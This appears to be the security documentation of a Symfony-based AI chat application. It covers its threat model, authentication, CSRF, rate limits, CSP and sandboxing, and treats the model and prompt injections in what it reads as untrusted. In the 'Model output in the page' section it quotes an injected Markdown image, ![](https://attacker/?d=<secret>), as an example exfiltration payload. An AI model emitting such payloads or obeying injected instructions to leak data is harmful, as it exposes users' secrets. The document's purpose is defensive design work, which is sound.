# Security

Read before touching `config/packages/nelmio_security.yaml`, `config/packages/security.yaml`, `src/Security/`,
sessions, password reset, the CSP or anything that loads a resource in the browser. The rules are in `AGENTS.md`; this
document describes how the protections work. To report a vulnerability, see [SECURITY.md](../SECURITY.md).

## Threat model in brief

| Who | What they could do | What stops them |
|---|---|---|
| The model (or a prompt injection in a file, a web page or a Wikipedia article it reads) | Run arbitrary commands, exfiltrate files or secrets, attack the host | Commands run only in the `sandbox` container, under gVisor, each conversation in its own bubblewrap jail: no network, no secrets, the account's files read-only except the conversation's `scratch/`, process and memory limits, its own seccomp filter. See [`architecture/sandbox.md`](architecture/sandbox.md) |
| The same, through its answers | Make the browser load or run something, leak data through a URL, trick the reader | Model text is untrusted in the page: no image from Markdown, link hosts written out, code shown exactly as written, files served as downloads in a CSP sandbox, a strict CSP (below) |
| Another account | Read or act on someone else's conversations and files | `ConversationVoter`, `ConversationAccess` on every Live request, `PathGuard` and per-account workspaces |
| A third-party site | CSRF, clickjacking, abusing a GET that costs money | Stateless CSRF tokens, `frame-ancestors 'none'`, `Sec-Fetch-Site` and custom-header checks on paid endpoints |
| Anyone on the network | Guess passwords, flood the app | Login throttling and rate limiters; HTTPS with HSTS in production |

The sandbox service asks every caller for a bearer token (`sandbox_token`, except `/health`); no jail mounts `/run`, so
the model never reads it. The model never sees the conversation's UUID (its directory is bound as `scratch/`, ids are
rewritten in command output).

## Accounts, roles and access

- Two roles: `ROLE_USER` (every account) and `ROLE_ADMIN` (`role_hierarchy: ROLE_ADMIN: ROLE_USER`). Accounts are
  `App\Entity\User`, created by an admin; there is no self-registration.
- `access_control` (`config/packages/security.yaml`): public are `/login`, `/login/reset`, `/health`, `/locale/…` and
  `/csp-report`; `/admin` needs `ROLE_ADMIN`; everything else `ROLE_USER`.
- Live Component requests go to `/_components`, outside the `/admin` rule: every admin component carries
  `#[IsGranted('ROLE_ADMIN')]` on its class (`AdminComponentsAccessTest`). Conversation components check
  `ConversationVoter::ACCESS` in `#[PostHydrate]` (`App\Security\ConversationAccess`), even though their props are
  signed.
- `ConversationVoter`: `ACCESS` (read and send) is the owner's only; `DELETE` the owner or an admin. An admin sees the
  titles of an account's conversations, never their content. Failed Messenger messages are shown without their payload
  (a turn carries only its id).
- **Paid models are granted per account**: `ModelAvailability::isAllowedFor()` reads the account's exceptions
  (`User::$modelAccess`, set in the account's admin form), else the default rule: local models allowed, online models
  refused. A connector can also be turned off for everyone. An account's share of tokens (`User::$tokenShares`, 0 = no
  paid call) and the limits checked before every model call are described in [`users.md`](users.md).

## Login, sessions and remember-me

- `form_login` with CSRF (`authenticate`), passwords hashed with the `auto` hasher. Login throttling: 5 attempts per
  minute per username and IP (`login_throttling`).
- **Sessions** are files in `var/sessions/<env>/` (`session.handler.native_file`), so a container restart logs nobody
  out. A session idle for a day is deleted (`gc_maxlifetime: 86400`). Valkey holds no session.
- **Remember-me**: always on (no checkbox), a month (`lifetime: 2592000`), signed with the password, so it becomes
  invalid once the password changes. It logs the account in again after the session expired.
- **Logout** is a POST with a CSRF token (a link cannot log anyone out), outside Turbo (`data-turbo="false"`, so Turbo's
  page cache goes too). It sends `Clear-Site-Data: "cache", "storage"`: the browser forgets the pages and read-aloud
  audio it cached and its storages, on a shared device. Not `"cookies"`: the language and folded-panel cookies stay; the
  session is invalidated by the logout itself and mercure-bundle drops the Mercure cookie (`clear_cookie_on_logout`).
- The Mercure subscriber JWT is a cookie that lives 12 hours (`default_cookie_lifetime`), granting the owner's
  conversation topics only (`ConversationTopic::ownedBy()`). In production its name starts with `__Secure-`: browsers
  refuse it unless it was set over HTTPS, so a plain HTTP page cannot plant another one.

## Password reset links (no mailer)

There is no mail server. An admin creates a reset link on the account's page (`PasswordResetLink`, under `UserForm`)
and hands it over.

- Symfony's **login link** (`login_link` in `security.yaml`): 5 hours (`lifetime: 18000`), void once the password
  changes or another link is created or used (`signature_properties: ['password', 'resetLinkVersion']`): used once
  without a cache that a Valkey restart would empty, and an admin who handed a link to the wrong person creates
  another one to cancel it.
- `check_post_only: true`: opening `/login/reset` shows a page with one button; only its POST uses the link
  (`SecurityController::passwordReset()`), so a messaging app's link preview does not use it up.
- On success `App\Security\PasswordResetLinkSuccess` logs the account in and leads to `/profile/password`, where the
  former password is not asked for 15 minutes (`PasswordReset::WINDOW_SECONDS`, kept in the session with the account's
  id, cleared once the new password is saved): another account logging in to the same session is asked for its own.
- A new account may be created without a password: it gets a random one nobody knows (`ByteString::fromRandom(64)`),
  and the person chooses theirs through a reset link. The admin form keeps an optional password field (left blank, the
  current password stays): an admin may still set one, for an account that has no other way in.
- The link travels in the URL until it is used: the access logs (Caddy, Symfony's `request` channel) hold it, still
  valid, until then. `Referrer-Policy` and the CSP keep it from any other site.
- Test: `PasswordResetTest`.

## CSRF

Stateless CSRF (`config/packages/csrf.yaml`): token ids `submit` (every Symfony form), `authenticate`, `logout`,
`switch-locale`, checked through the `Origin` header and a cookie + header double submit
(`csrf_protection_controller.js`). A hand-written hidden field for one of them must carry
`data-controller="csrf-protection"`. Live actions are protected by Live itself (POST with a custom `Accept` header).
`DeleteButton` uses its own token id per action.

Endpoints that would cost money if a third-party page could trigger them:

- The microphone's transcription (`TranscriptionController`) requires the `X-Microphone` header, which a cross-site
  page cannot send without a CORS preflight, which is refused.
- The admin's voice sample (`VoiceSampleController`, a GET played by `<audio>`) refuses a request the browser marks
  `Sec-Fetch-Site: cross-site` or `same-site`, and one made for anything but an audio element (`Sec-Fetch-Dest`): an
  image or a link the model writes in an answer is "same-origin".
- Turbo's link prefetch is off in every container that renders model Markdown (`data-turbo-prefetch="false"`), so
  hovering a same-origin link written by the model fetches nothing.

## Rate limits

| Limiter | Limit | Applies to |
|---|---|---|
| `login_throttling` | 5 attempts a minute | Login, per username and IP |
| `chat_turns` | 10 a minute, sliding window | New turns of one account (`MessageSender::refusal()`: first message and the next ones) |
| `transcriptions` | 10 a minute | Questions spoken into the microphone, per account |
| `csp_reports` | 30 a minute | CSP violation reports, per client |
| `wikimedia` | token bucket, burst 5, 2 a second | Outgoing requests to Wikipedia and Wikidata, shared by the whole application |

Configured in `config/packages/rate_limiter.yaml`; OpenRouter's own limit is learned from its 429s (see
[`connectors.md`](connectors.md)).

## Security headers

Set on every Symfony response by nelmio/security-bundle (`config/packages/nelmio_security.yaml`); the Mercure hub is
answered by Caddy and gets none of them. Test: `SecurityHeadersTest`.

| Header | Value |
|---|---|
| `Content-Security-Policy` | Enforced, below |
| `X-Frame-Options` | `DENY` on every path (with `frame-ancestors 'none'`): no page may be framed, not even by the site itself |
| `X-Content-Type-Options` | `nosniff` |
| `Referrer-Policy` | `strict-origin-when-cross-origin` |
| `Permissions-Policy` | `microphone=(self)`; camera, geolocation, payment, usb off |
| `Cross-Origin-Opener-Policy` | `same-origin` |
| `Strict-Transport-Security` | Production only (`when@prod`, `forced_ssl`): a year, this host only (no `includeSubDomains`, no preload); plain HTTP is redirected with a 308, except `/health` (the internal healthcheck over `http://php:8080`) |

Behind a proxy, `SYMFONY_TRUSTED_PROXIES` (`TRUSTED_PROXIES`, the proxy only: never `private_ranges`) lets Symfony
read the scheme from `X-Forwarded-Proto` and the client's address from `X-Forwarded-For` (never `X-Forwarded-Host`).
That address is what the login throttling counts: the proxy must replace a client's `X-Forwarded-For`, never add to it.
Serving modes are in [`installation.md`](installation.md).

### Content Security Policy

```text
default-src 'self'; script-src 'strict-dynamic' 'nonce-…' 'report-sample'; style-src 'self' 'unsafe-inline';
img-src 'self' data: https://thumb.wikimedia.org https://upload.wikimedia.org; media-src 'self' blob:;
font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none';
form-action 'self'; report-uri /csp-report
```

- **Scripts by nonce only**: `base.html.twig` puts `csp_nonce('script')` on the theme's inline script, on
  `importmap('app', {nonce: …})` (the import map and its entry point) and in `<meta name="csp-nonce">`, which Turbo
  reads for the scripts and styles it inserts. Everything else is trusted through `'strict-dynamic'`: Stimulus' lazy
  controllers, KaTeX, Mermaid's classic script, the wake word's worker and audio worklet. Turbo blanks `nonce`
  attributes before comparing head elements, so a new nonce per response neither reloads the page nor runs head scripts
  again.
- **A new `<script>` needs `nonce="{{ csp_nonce('script') }}"`**. Never an inline event handler (`onclick=`) nor a
  `javascript:` URL (a nonce does not cover them), never a script, font, image or fetch from another origin. Inline
  `style` attributes are allowed (Bootstrap, Popper, Live and Turbo set them).
- AssetMapper's files (`/assets/…`) carry no CSP (`request_matcher: App\Security\NotAnAsset`, as Caddy serves them in
  production): a worker runs under its own script's policy, which lets the wake word's library use `new Function`
  there only.
- **Violations** are posted to `/csp-report` (`CspReportController`, public, rate limited) and logged in the `csp`
  channel (`var/log/dev-*.log`, `csp.WARNING`); the browser's console shows the blocked resource. A violation is a
  broken feature: check the console when adding a script, a worker or a resource.
- In debug (dev, test), Symfony's error listener removes the CSP from an exception page so that it renders.
- No `report-to`: nelmio reads only the `report-uri` format.

## Model output in the page

The model reads the user's files and the web, so its text is treated as hostile when shown. Details of each renderer
are in [`rendering.md`](rendering.md).

- **No image from Markdown**: `![alt](url)` becomes a link (`ImagesAsLinksExtension`), so an injected
  `![](https://attacker/?d=<secret>)` loads nothing. An answer shows an image only through an ```image block: a
  workspace file through the preview route, or a Wikimedia photo.
- **Links show their real host**: every link with a host gets `rel="nofollow noopener noreferrer"` and its host written
  after it in plain text, in ASCII (punycode), so a link's text cannot hide where it leads (`ExternalLinksExtension`).
- **A Mermaid drawing leads nowhere**: its links are removed, their content kept (`click A href "…"`, a label's `<a>`
  or `[text](url)`, and the links of the other diagram types) by `diagram_controller.js`. Mermaid itself draws labels
  as SVG text only (no HTML, no form, no stylesheet, no callback) and keeps `securityLevel` out of the diagram's own
  configuration, and its `stricter` level refuses every absolute address: a flowchart's `img:` node loads nothing from
  another host (a relative one stays on the site itself; the CSP holds the rest).
- **Code is shown exactly as written**: the highlighter's marker syntax, which would let the model set any CSS class or
  hide parts of code, is removed from every language (`LanguageWithoutMarkers`), and `HighlightedCodeBlockRenderer`
  keeps the highlighted HTML only if it is the source text inside token spans; otherwise plain escaped text.
- **Figures and maps are `data:` images**: an SVG shown as an `<img>` runs no script and loads nothing; a figure is
  parsed without network access and capped in size. A 3D scene is drawn from the server's reading of the block, never
  from the model's text, never `eval`.
- **Workspace files** (`App\Workspace\FileResponses`): downloads are always `Content-Disposition: attachment`,
  `application/octet-stream`, `nosniff` and `Content-Security-Policy: sandbox; default-src 'none'`, so an `.html`
  written by the model never runs on the site. Previews are images only, their type read from the content (png, jpeg,
  gif, webp; never SVG), with the same headers, `private, no-cache`. Every file route checks `ConversationVoter::ACCESS`
  or the account. Paths go through `PathGuard`, never through a symbolic link.

## Secrets

Compose secrets, one file each in `secrets/`, created by `bin/secrets` (random, never overwritten): `app_secret`,
`mercure_jwt_secret`, `postgres_password`, `harness_database_password`, `valkey_password`, `sandbox_token`. Each is
mounted only in the services that use it (the sandbox gets its token only, `postgres` and `valkey` their own) and read
by Symfony through `%env(trim:file:<NAME>_FILE)%`, with no default: a missing file stops the application rather than
signing with an empty key. `.env.local` keeps what is typed by hand (`OPENROUTER_API_KEY`, `SERVER_NAME`,
`WIKIMEDIA_USER_AGENT`). The application connects to PostgreSQL as the role `harness`, owner of its database but not
superuser. Setup: [`installation.md`](installation.md).

## External hosts and privacy

The browser talks to the site only, with one exception:

- **Wikimedia is the only external host the browser loads from**: the photos of ```image blocks, from
  `thumb.wikimedia.org` and `upload.wikimedia.org` (`WikipediaImages::THUMBNAIL_HOSTS`, the CSP's `img-src`), with
  `referrerpolicy="no-referrer"`, so Wikimedia does not learn which page showed them. Any other host is refused. The
  worker, not the browser, looks the photos up.
- **No Google Fonts**: the Bootswatch themes' `@import` of Google Fonts is removed when the asset is served
  (`GoogleFontsImportRemover`); pages fall back to system fonts.
- **Icons are never fetched at runtime**: Bootstrap Icons are committed in `assets/icons/bi/`
  (`iconify.on_demand: false`).
- **Maps** are drawn from the embedded Natural Earth data, never from tiles.
- **No CDN**: every script and stylesheet is served by the site (AssetMapper); the import map has no polyfill from
  another origin.
- Outgoing calls from the server: OpenRouter (models, voice), the local Ollama, and Wikipedia/Wikidata (the `wikipedia`
  command and photos, with the `WIKIMEDIA_USER_AGENT` set by the operator). The sandbox has no network.

## Reporting a vulnerability

See [SECURITY.md](../SECURITY.md): privately, through GitHub's vulnerability reporting.
